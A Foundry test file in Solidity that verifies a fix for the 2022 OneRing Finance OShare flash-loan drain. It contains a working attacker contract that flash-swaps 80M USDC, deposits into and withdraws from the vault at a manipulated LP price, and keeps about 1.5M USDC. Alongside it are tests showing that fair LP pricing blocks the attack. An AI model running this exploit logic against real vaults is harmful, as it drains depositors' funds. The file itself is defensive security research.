// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.10;

import "forge-std/Test.sol";

// Patch verification for the OneRing Finance OShare drain (Fantom, 21 Mar 2022).
//
// The vault (proxy 0x4e33...a2FC) prices OShare from MultiStrategy.investedBalanceInUSD(),
// the sum of its sub-strategies' getUSDBalanceFromUnderlyingBalance(). Each sub-strategy
// valued its Uniswap-V2 stablecoin LP as reserve0 + reserve1 (both tokens at $1), which a
// flash-sized swap into the pair inflates. The fix values the LP at 2 * sqrt(reserve0 *
// reserve1) instead (fair LP pricing with both tokens at $1).
//
// The three funded sub-strategy implementations are verified on FTMScan, but the Playground
// bundle has no source for them (FTMScan is offline, Etherscan V2 does not serve Fantom), so
// this is a forge-only patch. patch/build-runtime.py rebuilds each original from the verified
// source (it reproduces the on-chain runtime) and writes the patched runtime to
// patch/runtime/<impl>.hex; this test etches those bytes over the implementations, so the
// sub-strategy proxies the vault uses run the fixed code.
//
// Run: _shared/run_poc.sh 2022-03-OneRing_exp --match-path test/OneRing_patch.sol -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IPairLike {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}

interface IOneRingVaultLike {
    function deposit(uint256 _amount, address _token) external;
    function depositSafe(uint256 _amount, address _token, uint256 _minAmount) external;
    function withdraw(uint256 _amount, address _underlying) external returns (uint256);
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function balanceWithInvested() external view returns (uint256);
    function getSharePrice() external view returns (uint256);
}

address constant USDC = 0x04068DA6C83AFCFA0e13ba15A6696662335D5B75;
address constant PAIR = 0xbcab7d083Cf6a01e0DdA9ed7F8a02b47d125e682;
address constant VAULT = 0x4e332D616b5bA1eDFd87c899E534D996c336a2FC;

// Sub-strategy implementations (behind the proxies 0x0e51..4438, 0x8a63..146D, 0x8DdF..4e33).
address constant SPOOKY_MAI_USDC_IMPL = 0xc5400B93C1e79Fc36a08b94d3DdC8071b7899785;
address constant SPIRIT_FRAX_USDC_IMPL = 0x35897aee0Cb4c09178826004db2b18Af79e49c4C;
address constant SPIRIT_MIM_USDC_IMPL = 0x511843EafF1550207950c728F3E8C989F5f50A2a;

/// The attack from test/OneRing_exp.sol (ContractTest.testExploit + hook), moved into its own
/// contract so it can run against both versions. Same calls, same amounts.
contract OneRingAttacker {
    IPairLike pair = IPairLike(PAIR);
    IERC20Like usdc = IERC20Like(USDC);
    IOneRingVaultLike vault = IOneRingVaultLike(VAULT);

    function run() external {
        pair.swap(80_000_000 * 1e6, 0, address(this), new bytes(1));
    }

    function hook(address, uint256 amount0, uint256, bytes calldata) external {
        usdc.approve(address(vault), type(uint256).max);
        vault.depositSafe(amount0, address(usdc), 1);
        vault.withdraw(vault.balanceOf(address(this)), address(usdc));
        usdc.transfer(msg.sender, (amount0 / 9999 * 10_000) + 10_000);
        usdc.transfer(tx.origin, usdc.balanceOf(address(this)));
    }
}

contract OneRingPatchTest is Test {
    string constant RT_SPOOKY_MAI = "patch/runtime/0xc5400b93c1e79fc36a08b94d3ddc8071b7899785.hex";
    string constant RT_SPIRIT_FRAX = "patch/runtime/0x35897aee0cb4c09178826004db2b18af79e49c4c.hex";
    string constant RT_SPIRIT_MIM = "patch/runtime/0x511843eaff1550207950c728f3e8c989f5f50a2a.hex";

    address constant ATTACKER_EOA = address(0xA77AC4E5);
    IERC20Like usdc = IERC20Like(USDC);
    IOneRingVaultLike vault = IOneRingVaultLike(VAULT);

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8552", 34_041_499); // same fork as test/OneRing_exp.sol
        vm.label(VAULT, "OneRing Vault");
        vm.label(USDC, "USDC");
        vm.label(PAIR, "USDC/wAnyRING pair");
    }

    function _etch(address impl, string memory file) internal {
        vm.etch(impl, vm.parseBytes(vm.trim(vm.readFile(file))));
    }

    function _applyPatch() internal {
        _etch(SPOOKY_MAI_USDC_IMPL, RT_SPOOKY_MAI);
        _etch(SPIRIT_FRAX_USDC_IMPL, RT_SPIRIT_FRAX);
        _etch(SPIRIT_MIM_USDC_IMPL, RT_SPIRIT_MIM);
    }

    function _attack() internal returns (OneRingAttacker a) {
        a = new OneRingAttacker();
        vm.prank(ATTACKER_EOA, ATTACKER_EOA); // tx.origin receives the surplus, as in the PoC
        a.run();
    }

    /// Control: on the original code the flash deposit + withdraw nets ~1.526M USDC.
    function test_vulnerable_flashDepositWithdrawDrainsVault() public {
        uint256 investedBefore = vault.balanceWithInvested();
        uint256 supplyBefore = vault.totalSupply();
        _attack();
        uint256 profit = usdc.balanceOf(ATTACKER_EOA);
        uint256 investedAfter = vault.balanceWithInvested();
        emit log_named_decimal_uint("attacker profit (USDC)", profit, 6);
        emit log_named_decimal_uint("vault invested USD before", investedBefore, 18);
        emit log_named_decimal_uint("vault invested USD after ", investedAfter, 18);
        assertEq(profit, 1_526_751_528_201); // the PoC's number
        assertEq(vault.totalSupply(), supplyBefore); // attacker's shares were all burned
        assertLt(investedAfter, investedBefore - 1_000_000e18); // >1M USD taken from OShare holders
    }

    /// Same attack against the fixed sub-strategies: the withdraw returns less USDC than was
    /// deposited (79,926,181 for 80,000,000), so repaying the flash loan (80,008,000.81)
    /// fails in USDC's transfer and the whole transaction reverts.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 investedBefore = vault.balanceWithInvested();
        uint256 supplyBefore = vault.totalSupply();
        uint256 priceBefore = vault.getSharePrice();

        OneRingAttacker a = new OneRingAttacker();
        vm.prank(ATTACKER_EOA, ATTACKER_EOA);
        vm.expectRevert(bytes("WERC10: transfer amount exceeds balance"));
        a.run();

        assertEq(usdc.balanceOf(ATTACKER_EOA), 0);
        assertEq(vault.totalSupply(), supplyBefore);
        assertEq(vault.balanceWithInvested(), investedBefore);
        assertEq(vault.getSharePrice(), priceBefore);
    }

    /// The same deposit -> withdraw round trip with the attacker's own 80M USDC (no flash
    /// loan, so nothing reverts): on the patched code it returns less than it put in, and the
    /// other OShare holders' value is not taken.
    function test_patched_selfFundedRoundTripNoProfit() public {
        _applyPatch();
        uint256 investedBefore = vault.balanceWithInvested();
        address whale = makeAddr("self-funded attacker");
        uint256 amount = 80_000_000e6;
        deal(USDC, whale, amount);

        vm.startPrank(whale);
        usdc.approve(VAULT, type(uint256).max);
        vault.depositSafe(amount, USDC, 1);
        uint256 got = vault.withdraw(vault.balanceOf(whale), USDC);
        vm.stopPrank();

        emit log_named_decimal_uint("USDC in ", amount, 6);
        emit log_named_decimal_uint("USDC out", got, 6);
        emit log_named_decimal_uint("vault invested USD before", investedBefore, 18);
        emit log_named_decimal_uint("vault invested USD after ", vault.balanceWithInvested(), 18);
        assertLt(got, amount);
        assertGe(vault.balanceWithInvested(), investedBefore * 999 / 1000);
    }

    /// At rest (balanced pools) the fair value is the same as the old reserve sum, so honest
    /// share pricing does not move: the patched share price is within 0.1% of the original.
    function test_patched_sharePriceUnchangedAtRest() public {
        uint256 investedOrig = vault.balanceWithInvested();
        uint256 priceOrig = vault.getSharePrice();
        _applyPatch();
        uint256 investedFixed = vault.balanceWithInvested();
        uint256 priceFixed = vault.getSharePrice();
        emit log_named_decimal_uint("invested USD, original", investedOrig, 18);
        emit log_named_decimal_uint("invested USD, patched ", investedFixed, 18);
        emit log_named_decimal_uint("share price, original", priceOrig, 18);
        emit log_named_decimal_uint("share price, patched ", priceFixed, 18);
        assertLe(investedFixed, investedOrig); // 2*sqrt(xy) <= x + y
        assertApproxEqRel(investedFixed, investedOrig, 0.001e18);
        assertApproxEqRel(priceFixed, priceOrig, 0.001e18);
    }

    /// An honest user deposits 10,000 USDC through deposit() (the vault's default 2% slippage
    /// floor) and withdraws all shares through withdraw(): both work on the patched code and
    /// the round trip returns at least 99% of the deposit.
    function test_patched_depositAndWithdrawStillWork() public {
        _applyPatch();
        address user = makeAddr("honest user");
        uint256 amount = 10_000e6;
        deal(USDC, user, amount);

        vm.startPrank(user);
        usdc.approve(VAULT, amount);
        vault.deposit(amount, USDC);
        uint256 shares = vault.balanceOf(user);
        assertGt(shares, 0);
        uint256 got = vault.withdraw(shares, USDC);
        vm.stopPrank();

        emit log_named_decimal_uint("OShare minted", shares, 18);
        emit log_named_decimal_uint("USDC returned", got, 6);
        assertEq(vault.balanceOf(user), 0);
        assertEq(usdc.balanceOf(user), got);
        assertGe(got, amount * 99 / 100);
        assertLe(got, amount);
    }
}
